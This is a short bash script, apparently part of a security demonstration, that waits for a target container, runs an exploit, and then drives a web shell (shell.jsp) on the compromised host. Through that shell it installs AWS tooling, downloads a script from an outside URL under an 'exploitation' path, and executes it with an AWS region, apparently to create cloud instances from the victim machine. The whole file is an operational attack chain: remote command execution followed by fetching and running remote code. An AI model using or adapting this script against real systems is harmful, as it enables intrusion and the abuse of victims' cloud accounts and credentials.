#!/bin/bash

echo "Instance in creation: $HOST"

# Wait until instance is available and container started
until curl -s -f -o /dev/null "http://${HOST}"
do
    echo "Waiting for docker container available on: http://${HOST}"
    sleep 5
done

echo "Container launched... continuing with the exploit"

# Global protect must be disabled
./exploit.sh


OUT=0

# Define the URL of the script and the desired filename
SCRIPT_URL="https://oppty-dev.myprismacloud.com/exploitation/create-e2-instance.sh"
SCRIPT_NAME="createInstance.sh"
REGION="eu-central-1"

# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

remote_exec OUT "apt update"
remote_exec OUT "apt install curl unzip awscli jq -y"

# Download the script to the remote machine and force the filename
remote_exec OUT "curl -o $SCRIPT_NAME $SCRIPT_URL"

# Make the script executable
remote_exec OUT "chmod +x $SCRIPT_NAME"

# Confirm the script is now executable
remote_exec OUT "./$SCRIPT_NAME $REGION"

echo "$OUT"
